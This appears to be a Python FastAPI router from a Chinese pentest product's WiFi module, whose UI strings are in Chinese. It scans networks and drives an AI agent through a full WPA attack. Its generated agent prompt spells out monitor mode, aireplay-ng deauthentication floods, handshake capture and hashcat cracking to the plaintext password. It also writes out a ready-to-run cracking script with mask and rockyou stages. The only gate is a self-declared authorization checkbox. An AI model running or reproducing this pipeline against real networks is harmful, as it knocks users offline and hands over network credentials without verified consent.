from __future__ import annotations

import asyncio
import re

from fastapi import APIRouter
from fastapi.responses import JSONResponse
from pydantic import BaseModel

from . import agent, events
from .kali import kali

router = APIRouter(prefix="/api/wifi", tags=["wifi"])

IFACE_RE = re.compile(r"^[A-Za-z0-9_.-]{1,16}$")

_STATUS_CMD = (
    'echo "==IW=="; (iw dev 2>/dev/null | sed -n "s/^[[:space:]]*Interface \\(.*\\)$/\\1/p"); '
    'echo "==SYS=="; for d in /sys/class/net/*; do n=${d##*/}; if [ -e "$d/wireless" ]; then echo "$n"; fi; done; '
    'echo "==MON=="; (iw list 2>/dev/null | grep -E "^[[:space:]]*\\*[[:space:]]*monitor" | wc -l); '
    'echo "==TOOLS=="; for t in iw nmcli aircrack-ng airodump-ng airmon-ng hcxdumptool reaver wifite hashcat lsusb; '
    'do printf "%s=%s\\n" "$t" "$(command -v $t 2>/dev/null || echo -)"; done; '

    'echo "==USBBUS=="; if [ -d /dev/bus/usb ]; then ls /dev/bus/usb/*/* 2>/dev/null | wc -l; else echo "none"; fi; '
    'echo "==USBDEV=="; (lsusb 2>/dev/null | grep -ciE "wireless|802\\.11|wlan|wi-?fi|atheros|ralink|realtek|mediatek|rtl8|mt7" || echo 0); '

    'echo "==FW=="; if [ -d /lib/firmware ] && [ -n "$(ls -A /lib/firmware 2>/dev/null)" ]; then echo "yes"; else echo "no"; fi; '
    'echo "==KVER=="; uname -r'
)

def _unavailable(reason: str, ifaces=None) -> dict:
    return {
        "ok": False,
        "items": [],
        "count": 0,
        "ifaces": ifaces or [],
        "error": reason,
    }

def _split_nmcli(line: str) -> list[str]:

    out: list[str] = []
    buf: list[str] = []
    esc = False
    for ch in line:
        if esc:
            buf.append(ch)
            esc = False
        elif ch == "\\":
            esc = True
        elif ch == ":":
            out.append("".join(buf))
            buf = []
        else:
            buf.append(ch)
    out.append("".join(buf))
    return out

def _parse_nmcli(text: str) -> list[dict]:
    items: list[dict] = []
    for raw in (text or "").splitlines():
        line = raw.strip()
        if not line or ":" not in line:
            continue
        f = _split_nmcli(line)
        if len(f) < 5:
            continue
        ssid, bssid, chan, signal, sec = f[0].strip(), f[1].strip(), f[2].strip(), f[3].strip(), f[4].strip()
        if not bssid:
            continue
        try:
            sig = int(re.sub(r"[^0-9-]", "", signal) or 0)
        except ValueError:
            sig = 0
        items.append({
            "ssid": ssid or "(隐藏 SSID)",
            "bssid": bssid,
            "chan": chan,
            "signal": sig,
            "sec": sec or "未知",
        })
    items.sort(key=lambda x: x["signal"], reverse=True)
    return items

def _parse_iw_scan(text: str) -> list[dict]:

    items: list[dict] = []
    cur: dict | None = None
    for raw in (text or "").splitlines():
        line = raw.rstrip()
        m = re.match(r"^BSS ([0-9a-fA-F:]{17})", line)
        if m:
            if cur and cur.get("bssid"):
                items.append(cur)
            cur = {"ssid": "(隐藏 SSID)", "bssid": m.group(1).lower(), "chan": "", "signal": -100, "sec": "开放"}
            continue
        if cur is None:
            continue
        s = line.strip()
        mc = re.match(r"^channel (\d+)", s)
        if mc:
            cur["chan"] = mc.group(1)
            continue
        ms = re.match(r"^signal: (-?\d+(?:\.\d+)?) dBm", s)
        if ms:
            cur["signal"] = int(float(ms.group(1)))
            continue
        mssid = re.match(r"^SSID: (.*)$", s)
        if mssid:
            val = mssid.group(1).strip()
            if val:
                cur["ssid"] = val
            continue
        if s.startswith("RSN:") or s.startswith("WPA:"):
            cur["sec"] = "WPA/WPA2"
            continue
        if s.startswith("capability:") and "Privacy" in s and cur["sec"] == "开放":
            cur["sec"] = "WEP/WPA"
            continue
    if cur and cur.get("bssid"):
        items.append(cur)
    items.sort(key=lambda x: x["signal"], reverse=True)
    return items

@router.get("/status")
async def wifi_status():

    try:
        out = await kali.run_simple(_STATUS_CMD, timeout=25, _wrap=False)
    except Exception as e:
        return JSONResponse(
            {"ok": False, "ifaces": [], "tools": {}, "error": "Kali 侧执行失败：" + str(e)[:120]},
            status_code=502,
        )

    ifaces: list[str] = []
    monitor = False
    tools: dict[str, bool] = {}
    info: dict[str, str] = {}
    section = ""
    for raw in (out or "").splitlines():
        line = raw.strip()
        if line.startswith("==") and line.endswith("=="):
            section = line.strip("=").upper()
            continue
        if not line:
            continue
        if section in ("IW", "SYS"):
            if line not in ifaces:
                ifaces.append(line)
        elif section == "MON":
            try:
                monitor = int(line) > 0
            except ValueError:
                monitor = False
        elif section == "TOOLS" and "=" in line:
            name, _, path = line.partition("=")
            tools[name.strip()] = path.strip() not in ("", "-")
        elif section in ("USBBUS", "USBDEV", "FW", "KVER"):
            info[section.lower()] = line

    usb_bus = 0
    try:
        usb_bus = int(info.get("usbbus", "none")) if info.get("usbbus", "none") != "none" else 0
    except ValueError:
        usb_bus = 0
    usb_wifi = 0
    try:
        usb_wifi = int(info.get("usbdev", "0") or 0)
    except ValueError:
        usb_wifi = 0
    fw = info.get("fw", "no") == "yes"
    has_aircrack = tools.get("aircrack-ng", False)

    if ifaces:
        hint = f"无线接口就绪：{', '.join(ifaces)}" + ("" if monitor else "（该网卡不支持 monitor 模式，抓包/踢线会失败）")
        diag = "ready"
    elif usb_bus == 0:
        diag = "no-usb-bus"
        hint = (
            "容器看不到 USB 总线（/dev/bus/usb 不存在），宿主机的无线网卡没有接进来。"
            "Windows 全量版：直通组件已随安装器装好，插上外接 USB 无线网卡后重启桌面「SOOJOY.AI 全量版」启动器即可自动挂载；"
            "笔记本内置 PCIe 网卡（Intel AX201 等）穿不过 WSL2，无法用于抓包，必须用 USB 网卡。"
            "Linux/飞牛：启动参数加 --device=/dev/bus/usb。"
        )
    elif usb_wifi == 0:
        diag = "usb-no-wifi"
        hint = (
            "USB 总线已直通，但没识别到无线网卡。把 USB 无线网卡（RTL8812AU / MT7612U 这类支持 monitor 模式的）"
            "插到宿主机后被 usbipd 绑定并 attach 到容器，然后点「重新检测」。"
        )
    elif not fw:
        diag = "no-firmware"
        hint = "无线网卡已直通，但容器内没有 /lib/firmware，驱动起不来。点「一键补齐无线组件」自动安装固件与工具。"
    else:
        diag = "driver"
        hint = (
            "网卡已直通、固件也在，但内核没起 wlan 接口：多半是该芯片驱动不在宿主内核里（WSL2 内核模块有限），"
            "换一块 RTL8812AU / MT7612U 这类 WSL2 现成驱动的网卡，或改用一台原生 Linux（Kali）机器执行同一套命令。"
        )
    return {
        "ok": True,
        "wireless": bool(ifaces),
        "monitor": monitor,
        "ifaces": ifaces,
        "tools": tools,
        "crack_ready": has_aircrack and tools.get("airmon-ng", False),
        "usb_bus": usb_bus,
        "usb_wifi": usb_wifi,
        "firmware": fw,
        "kernel": info.get("kver", ""),
        "diag": diag,
        "note": hint,
    }

@router.get("/scan")
async def wifi_scan(iface: str = ""):

    iface = (iface or "").strip()
    if iface and not IFACE_RE.match(iface):
        return JSONResponse({"ok": False, "items": [], "error": "接口名不合法"}, status_code=400)

    if iface:
        cmd = f'nmcli -t -f SSID,BSSID,CHAN,SIGNAL,SECURITY device wifi list 2>/dev/null; echo "==IW=="; iw dev {iface} scan 2>/dev/null'
    else:
        cmd = 'nmcli -t -f SSID,BSSID,CHAN,SIGNAL,SECURITY device wifi list 2>/dev/null'

    try:
        out = await kali.run_simple(cmd, timeout=40, _wrap=False)
    except Exception as e:
        return JSONResponse(
            {"ok": False, "items": [], "count": 0, "error": "扫描失败：" + str(e)[:120]},
            status_code=502,
        )

    nmcli_part, _, iw_part = (out or "").partition("==IW==")
    items = _parse_nmcli(nmcli_part)
    source = "nmcli"
    if not items and iw_part:
        items = _parse_iw_scan(iw_part)
        source = "iw"

    if not items:
        reason = (
            "没有扫到任何 AP。最常见原因是当前 Kali 侧没有无线网卡（容器/NAS 默认无无线硬件），"
            "或网卡未开启、驱动不支持扫描。"
        )
        low = (out or "").lower()
        if "networkmanager" in low or "not running" in low:
            reason = "NetworkManager 未运行或未管理无线网卡，可在终端用 airmon-ng / iw dev 手动确认网卡状态。"
        elif "operation not permitted" in low or "permission denied" in low:
            reason = "Kali 侧权限不足：需要 root 或 NET_ADMIN 能力才能扫描无线。"
        return _unavailable(reason)

    return {"ok": True, "items": items, "count": len(items), "source": source, "iface": iface}

_GPU_CMD = (
    'hashcat -I 2>&1 | grep -E "Type\\.+|Name\\.+|Vendor\\.+" ; '
    'echo "==PCI=="; (lspci 2>/dev/null | grep -iE "vga|3d|display" || echo -)'
)

def _parse_hashcat_devices(text: str) -> tuple[list[dict], bool]:
    devices: list[dict] = []
    cur: dict | None = None
    for raw in (text or "").splitlines():
        line = raw.strip()
        if line.startswith("=="):
            break
        m = re.match(r"^Type\s*\.+\s*:?\s*(CPU|GPU|FPGA|ACCEL)$", line)
        if m:
            if cur and cur.get("type"):
                devices.append(cur)
            cur = {"type": m.group(1), "name": "", "vendor": ""}
            continue
        m = re.match(r"^Name\s*\.+\s*:?\s*(.+)$", line)
        if m and cur is not None:
            cur["name"] = m.group(1).strip()
            continue
        m = re.match(r"^Vendor\s*\.+\s*:?\s*(.+)$", line)
        if m and cur is not None:
            cur["vendor"] = m.group(1).strip()
            continue
    if cur and cur.get("type"):
        devices.append(cur)
    return devices, any(d.get("type") == "GPU" for d in devices)

@router.get("/gpu")
async def wifi_gpu():

    try:
        out = await kali.run_simple(_GPU_CMD, timeout=60, _wrap=False)
    except Exception as e:
        return JSONResponse({"ok": False, "error": "算力探测失败：" + str(e)[:120]}, status_code=502)

    head, _, pci_part = (out or "").partition("==PCI==")
    devices, has_gpu = _parse_hashcat_devices(head)
    pci = [x.strip() for x in (pci_part or "").splitlines() if x.strip() and x.strip() != "-"]
    gpu_names = [d.get("name") or d.get("vendor") or "GPU" for d in devices if d.get("type") == "GPU"]
    note = (
        "已检测到 GPU：" + "、".join(gpu_names) + "，hashcat 会走 GPU 掩码爆破（-m 22000）。"
        if has_gpu
        else "Kali 侧没有可用 GPU（只有 CPU / PoCL 软 OpenCL）：hashcat 仍可跑掩码爆破，但速率只有每秒几万级，"
             "长掩码会很慢。要真正用 GPU，需要在宿主机装好驱动并给 Kali 容器透传显卡（docker run 加 --gpus all 或 --device）。"
    )
    return {"ok": True, "has_gpu": has_gpu, "devices": devices, "gpu_names": gpu_names, "pci": pci[:6], "note": note}

class WifiAiIn(BaseModel):
    ssid: str = ""
    bssid: str = ""
    chan: str = ""
    iface: str = ""
    tier: str = "standard"
    turns: int | None = None
    authorized: bool = False

_BSSID_RE = re.compile(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")

_BG_TASKS: set[asyncio.Task] = set()

def _spawn(coro) -> asyncio.Task:
    task = asyncio.create_task(coro)
    _BG_TASKS.add(task)
    task.add_done_callback(_BG_TASKS.discard)
    return task

def build_ai_prompt(ssid: str, bssid: str, chan: str, iface: str) -> str:
    bssid_txt = bssid or "未知（自己扫）"
    chan_txt = chan or "未知（自己扫）"
    iface_txt = iface or "自动选择（iw dev 里第一个无线接口）"
    return (
        "【WiFi 专项 · 授权无线审计】客户已书面授权只针对下面这一个无线网络做安全评估，"
        "其余无线网络一律不碰。\n"
        f"无线名称（SSID）：{ssid}\n"
        f"BSSID：{bssid_txt}\n"
        f"信道：{chan_txt}\n"
        f"接口：{iface_txt}\n\n"
        "按顺序执行，每一步先说明意图再动手；环境不满足就如实说明，禁止编造数据：\n"
        "1) 先自检硬件与工具：run_shell 执行 `iw dev; ls /sys/class/net; lsusb 2>/dev/null | head; ls /lib/firmware | head -3`。\n"
        "   - 没有无线接口但 lsusb 里有无线网卡：说明驱动/固件没起来，先执行 "
        "`apt-get update && for p in firmware-atheros firmware-ralink firmware-realtek firmware-iwlwifi firmware-misc-nonfree wireless-regdb usbutils; do "
        "apt-get install -y --no-install-recommends $p || echo skip $p; done`，再 `ip link` / `iw dev` 复查；仍无接口就按下面的「无法继续」处理。\n"
        "   - 没有接口且 lsusb 里也没有无线网卡：说明网卡没接进容器，**不要直接结束**，先给客户一条可执行的做法："
        "Windows 全量版让客户插上外接 USB 无线网卡（RTL8812AU / MT7612U 这类），然后重新双击桌面启动器（直通组件安装时已装好，会自动挂载）；"
        "笔记本内置 PCIe 网卡（Intel AX201 等）穿不过 WSL2，不能用于抓包。Linux/飞牛用 --device=/dev/bus/usb 挂载。把这条指引原样写给客户后结束本步。\n"
        "   - 缺少工具（hashcat / hcxtools / aircrack-ng / iw）时自己装，不要问客户："
        "`apt-get update && apt-get install -y --no-install-recommends hashcat hcxtools aircrack-ng iw wireless-regdb`。\n"
        "2) 有网卡则定位目标：`iw dev <iface> scan` 或 `nmcli -t -f SSID,BSSID,CHAN,SIGNAL,SECURITY device wifi list`，"
        "找到与该 SSID 完全一致（区分大小写、含空格）的条目，取出 BSSID、信道、加密方式。"
        "SSID 为隐藏网络或扫不到真实名字时，直接说明“拿不到 SSID 就无法计算 PMK”并结束；"
        "加密是 WPA3/SAE 或 802.1X 企业认证时，说明本方法不适用并结束。\n"
        "3) 进入 monitor 模式：`airmon-ng check kill; airmon-ng start <iface>`，记下新的 monitor 接口名"
        "（通常 wlan0mon，以 airmon-ng 输出为准）。\n"
        "4) 抓握手 + 自动踢线：`mkdir -p /data/wifi` 后启动 "
        "`airodump-ng -c <信道> --bssid <BSSID> -w /data/wifi/<短名> <mon接口>` 抓包，"
        "同时用 `aireplay-ng -0 5 -a <BSSID> <mon接口>`（已知客户端时加 `-c <客户端MAC>` 更精准，"
        "不加就是对该 AP 广播，影响面更大，优先找客户端）触发重连，最多 3 轮、每轮 15–20 秒，"
        "每轮结束检查抓包文件里是否已有握手（`aircrack-ng /data/wifi/<短名>-01.cap` 输出里出现 handshake，"
        "或 `hcxpcapngtool -o /tmp/x.22000 <cap>` 报告 EAPOL/PMKID pairs）。抓到即停，抓不到就报告已试轮次与原因。\n"
        "5) 转换格式：`hcxpcapngtool -o /data/wifi/<短名>.22000 /data/wifi/<短名>-01.cap`，"
        "确认 22000 文件非空，PSK/PMKID 行数大于 0。\n"
        "6) 先跑 GPU 掩码（不用字典），逐级上，每级 run_shell 给足 timeout（单级 600–900 秒），"
        "记录速率、耗时、已覆盖空间；每级开始前先 `hashcat -m 22000 /data/wifi/<短名>.22000 --show "
        "--potfile-path /data/wifi/hashcat.pot` 判断是否已命中，命中就立刻停：\n"
        "   a. 纯数字 6 位 `?d?d?d?d?d?d`、8 位 `?d?d?d?d?d?d?d?d`（家用/宽带默认口令主力）\n"
        "   b. 上述数字掩码各加后缀 `!`、`@`、`#`、`!@#` 再跑一遍（如 `?d?d?d?d?d?d?d?d!`、`?d?d?d?d?d?d?d?d!@#`）\n"
        "   c. 11 位手机号 `1?d?d?d?d?d?d?d?d?d?d` 及其 `!` 后缀版本\n"
        "   d. 6 小写字母 + 2 数字 `?l?l?l?l?l?l?d?d`（拼音习惯），以及它的 `!`、`!@#` 后缀版本\n"
        "   e. 首字母大写 + 5 小写 + 2 数字 `?u?l?l?l?l?l?d?d` 及其 `!` 后缀版本\n"
        "   f. 纯数字 7 位、9 位补漏\n"
        "7) 掩码都没命中，再上字典：只有 rockyou（`/data/wifi/wordlists/rockyou.txt`）。若文件不存在，"
        "先说明“缺 rockyou 字典，可在「字典」卡从加速源拉取”，不要自己造字典；存在则依次跑 "
        "`-a 0 rockyou.txt -r /usr/share/hashcat/rules/OneRuleToRuleThemAll.rule`（若规则文件在）、"
        "`-a 0 rockyou.txt -r /usr/share/hashcat/rules/best64.rule`、`-a 0 rockyou.txt`。\n"
        "8) 全都没命中时，报告已覆盖的空间与下一步建议（换 GPU 机器 / 加长掩码 / 补定向字典），不要声称已破解。\n"
        "9) 命中后立刻停：`hashcat --show -m 22000 /data/wifi/<短名>.22000 --potfile-path /data/wifi/hashcat.pot` "
        "取出明文口令，原样记录为凭据级证据。\n"
        "10) 结束用中文总结：SSID/BSSID、加密类型、是否拿到握手、掩码与字典各阶段（掩码、速率、耗时）、"
        "明文口令（命中时）、未命中时的结论与建议。\n"
        "硬性约束：只操作这一个已授权 SSID；不做钓鱼热点 / Evil Twin / 强制下线别人业务；"
        "所有命令走 run_shell；不写入任何未被要求的外部地址。"
    )

def start_wifi_ai(
    ssid: str,
    bssid: str = "",
    chan: str = "",
    iface: str = "",
    tier: str = "standard",
    turns: int | None = None,
) -> str:

    prompt = build_ai_prompt(ssid, bssid, chan, iface)
    t = (tier or "standard").strip().lower()
    if t not in ("quick", "standard", "deep"):
        t = "standard"
    target = bssid or ssid
    tid = events.manager.create(
        target=f"wifi://{ssid}" if not bssid else f"wifi://{ssid}@{bssid}",
        prompt=prompt,
        mode="agent",
        command=f"wifi-ai:ssid={ssid}" + (f";bssid={bssid}" if bssid else ""),
    )
    _spawn(agent.run_agent(tid, target, prompt, skill_ids=[], preset="wifi", tier=t, turns=turns))
    return tid

@router.get("/prepare")
def wifi_prepare():

    return {
        "ok": True,
        "command": (
            "apt-get update && for p in firmware-atheros firmware-ralink firmware-realtek firmware-iwlwifi "
            "firmware-misc-nonfree wireless-regdb usbutils hcxtools hashcat aircrack-ng iw wifite; do "
            "apt-get install -y --no-install-recommends $p || echo \"[skip] $p\"; done; "
            "echo '== 复查 =='; iw dev; ls /lib/firmware | head -3; command -v hashcat"
        ),
        "note": "装完点「重新检测」；固件与 hashcat 都在 Kali 侧，装一次即可常驻。",
    }

@router.post("/ai")
async def wifi_ai(body: WifiAiIn):

    ssid = (body.ssid or "").strip()
    if not ssid:
        return JSONResponse({"ok": False, "error": "请先填无线名称（SSID）"}, status_code=400)
    if len(ssid) > 64:
        return JSONResponse({"ok": False, "error": "SSID 长度异常（≤32 字节）"}, status_code=400)

    bssid = (body.bssid or "").strip().lower()
    if bssid and not _BSSID_RE.match(bssid):
        return JSONResponse({"ok": False, "error": "BSSID 格式应为 AA:BB:CC:DD:EE:FF"}, status_code=400)

    chan = (body.chan or "").strip()
    if chan and not re.match(r"^\d{1,3}$", chan):
        return JSONResponse({"ok": False, "error": "信道应为数字"}, status_code=400)

    iface = (body.iface or "").strip()
    if iface and not IFACE_RE.match(iface):
        return JSONResponse({"ok": False, "error": "接口名不合法"}, status_code=400)

    if not body.authorized:
        return JSONResponse(
            {"ok": False, "error": "无线审计需要先确认：已有客户对该无线网络的书面授权"},
            status_code=400,
        )

    try:
        tier = (body.tier or "standard").strip().lower()
        if tier not in ("quick", "standard", "deep"):
            tier = "standard"
        turns = body.turns if body.turns and body.turns > 0 else None
        tid = start_wifi_ai(ssid, bssid, chan, iface, tier, turns)
    except Exception as e:
        return JSONResponse({"ok": False, "error": "启动 WiFi 专项任务失败：" + str(e)[:120]}, status_code=500)
    return {"ok": True, "task_id": tid, "tier": tier}

_PATH_RE = re.compile(r"^/[A-Za-z0-9_./-]{1,180}$")

_CRACK_TMPL = r"""#!/bin/bash
set -u
D=/data/wifi
H="@@HASH@@"
P=/data/wifi/hashcat.pot
WL="$D/wordlists"
RT=@@RUNTIME@@
BEST64=/usr/share/hashcat/rules/best64.rule
ONERULE=/usr/share/hashcat/rules/OneRuleToRuleThemAll.rule
OPTS="-O -w 4 --force --status --status-timer 20 --runtime $RT"
hit(){ [ -s "$P" ] && hashcat -m 22000 "$H" --show --potfile-path "$P" 2>/dev/null | grep -q ":"; }
say(){ echo; echo "===== $* ====="; }
mask(){ hit && return 0; say "$1"; hashcat -m 22000 -a 3 "$H" "$2" --potfile-path "$P" $OPTS; }
word(){ hit && return 0; say "$1"; if [ -n "$3" ] && [ -f "$3" ]; then hashcat -m 22000 -a 0 "$H" "$2" -r "$3" --potfile-path "$P" $OPTS; else hashcat -m 22000 -a 0 "$H" "$2" --potfile-path "$P" $OPTS; fi; }
report(){ echo; echo "===== 已命中口令 ====="; hashcat -m 22000 "$H" --show --potfile-path "$P" 2>/dev/null; }
[ -s "$H" ] || { echo "[!] 缺少 $H —— 先点「先转 22000 格式」"; exit 1; }
echo "[i] 握手文件：$H"; echo "[i] 每阶段上限 ${RT} 秒"; echo "[i] 顺序：先 GPU 掩码（带 ! @ # !@# 后缀），掩码不中再跑 rockyou"
if hashcat -I 2>/dev/null | grep -qE "Type\.+: *GPU"; then echo "[i] 已检测到 GPU，掩码阶段走显卡"; else echo "[i] 未检测到 GPU，本次按 CPU（PoCL）速率运行，掩码阶段会明显偏慢"; fi
mask "纯数字 6 位"               "?d?d?d?d?d?d"
mask "纯数字 8 位"               "?d?d?d?d?d?d?d?d"
mask "纯数字 6 位 + !"            "?d?d?d?d?d?d!"
mask "纯数字 8 位 + !"            "?d?d?d?d?d?d?d?d!"
mask "纯数字 6 位 + @"            "?d?d?d?d?d?d@"
mask "纯数字 8 位 + @"            "?d?d?d?d?d?d?d?d@"
mask "纯数字 6 位 + #"            "?d?d?d?d?d?d#"
mask "纯数字 8 位 + #"            "?d?d?d?d?d?d?d?d#"
mask "纯数字 6 位 + !@#"          "?d?d?d?d?d?d!@#"
mask "纯数字 8 位 + !@#"          "?d?d?d?d?d?d?d?d!@#"
mask "11 位手机号"                "1?d?d?d?d?d?d?d?d?d?d"
mask "11 位手机号 + !"            "1?d?d?d?d?d?d?d?d?d?d!"
mask "6 小写字母 + 2 数字"          "?l?l?l?l?l?l?d?d"
mask "6 小写字母 + 2 数字 + !"      "?l?l?l?l?l?l?d?d!"
mask "6 小写字母 + 2 数字 + !@#"    "?l?l?l?l?l?l?d?d!@#"
mask "首字母大写 + 5 小写 + 2 数字"  "?u?l?l?l?l?l?d?d"
mask "首字母大写 + 5 小写 + 2 数字 + !" "?u?l?l?l?l?l?d?d!"
mask "纯数字 7 位"                "?d?d?d?d?d?d?d"
mask "纯数字 7 位 + !"            "?d?d?d?d?d?d?d!"
mask "纯数字 9 位"                "?d?d?d?d?d?d?d?d?d"
for f in @@DICTS@@; do
  [ -s "$f" ] || { echo "[i] 跳过缺失字典：$f（可在「字典」卡里拉取 rockyou）"; continue; }
  [ -f "$ONERULE" ] && word "$(basename "$f") + OneRule 规则" "$f" "$ONERULE"
  word "$(basename "$f") + best64 规则" "$f" "$BEST64"
  word "$(basename "$f") 原样" "$f" ""
done
if hit; then report; echo "[OK] 已命中，流程结束"; exit 0; fi
echo; echo "[x] 掩码与 rockyou 都没命中（每阶段上限 ${RT} 秒）。下一步建议："
echo "    1) 换 GPU 机器，或给 Kali 容器透传显卡后重跑：同一 potfile 会接着用，不重复劳动"
echo "    2) 加跑更长的掩码（10 位数字、9 位字母+2 数字），或补一份中文/社工字典"
echo "    3) 用已知信息（企业名、房号、电话、生日、SSID）生成定向字典，再跑 -a 0 + 规则"
report
"""

DEFAULT_DICTS = [
    "/data/wifi/wordlists/rockyou.txt",
]

def build_crack_script(hashfile: str, dicts: list[str], runtime: int = 900) -> str:
    quoted = " ".join('"%s"' % d for d in dicts) if dicts else '""'
    return (
        _CRACK_TMPL
        .replace("@@HASH@@", hashfile)
        .replace("@@RUNTIME@@", str(runtime))
        .replace("@@DICTS@@", quoted)
    )

class CrackIn(BaseModel):
    hashfile: str = "/data/wifi/wifi.22000"
    dicts: list[str] = []
    runtime: int = 900

@router.post("/crack")
async def wifi_crack(body: CrackIn):

    hashfile = (body.hashfile or "").strip() or "/data/wifi/wifi.22000"
    if not _PATH_RE.match(hashfile):
        return JSONResponse({"ok": False, "error": "握手 hash 路径不合法"}, status_code=400)

    dicts: list[str] = []
    for d in (body.dicts or []):
        d = str(d or "").strip()
        if not d:
            continue
        if not _PATH_RE.match(d):
            return JSONResponse({"ok": False, "error": "字典路径不合法：" + d[:60]}, status_code=400)
        dicts.append(d)
    if not dicts:
        dicts = list(DEFAULT_DICTS)

    runtime = max(60, min(int(body.runtime or 900), 1800))
    script = build_crack_script(hashfile, dicts, runtime)

    writer = (
        "mkdir -p /data/wifi /data/wifi/wordlists && cat > /data/wifi/crack.sh <<'WSH_EOF'\n"
        + script
        + "\nWSH_EOF\nchmod +x /data/wifi/crack.sh && wc -l /data/wifi/crack.sh && bash -n /data/wifi/crack.sh && echo '[i] 脚本就绪：/data/wifi/crack.sh'"
    )
    try:
        out = await kali.run_simple(writer, timeout=40, _wrap=False)
    except Exception as e:
        return JSONResponse({"ok": False, "error": "脚本下发失败：" + str(e)[:120]}, status_code=502)
    if "[i] 脚本就绪" not in (out or ""):
        return JSONResponse({"ok": False, "error": "脚本写入/语法校验失败：" + (out or "")[-200:]}, status_code=500)

    return {"ok": True, "cmd": "bash /data/wifi/crack.sh", "script": script, "runtime": runtime, "dicts": dicts}

class DictPullIn(BaseModel):
    name: str = ""
    base: str = "https://www.soojoy.net/pentest/dict/"

@router.post("/dict")
async def wifi_dict_pull(body: DictPullIn):

    name = (body.name or "").strip()
    if not re.match(r"^[A-Za-z0-9_.-]{1,64}$", name):
        return JSONResponse({"ok": False, "error": "字典文件名只能字母数字 _ - ."}, status_code=400)
    base = (body.base or "").strip()
    if not re.match(r"^https?://[A-Za-z0-9_.:/%?=&+-]{4,200}$", base):
        return JSONResponse({"ok": False, "error": "字典源需为 http(s) 地址"}, status_code=400)
    if not base.endswith("/"):
        base += "/"
    url = base + name
    target = "/data/wifi/wordlists/" + name
    cmd = (
        "mkdir -p /data/wifi/wordlists && cd /data/wifi/wordlists && "
        "curl -fL --retry 3 --retry-delay 2 -o '" + name + "' '" + url + "' && "
        "case '" + name + "' in "
        "*.gz) gunzip -kf '" + name + "' ;; "
        "*.zip) unzip -o '" + name + "' ;; "
        "*.7z) 7z x -y '" + name + "' ;; "
        "esac; "
        "ls -lh /data/wifi/wordlists | tail -12"
    )
    return {"ok": True, "cmd": cmd, "url": url, "target": target}
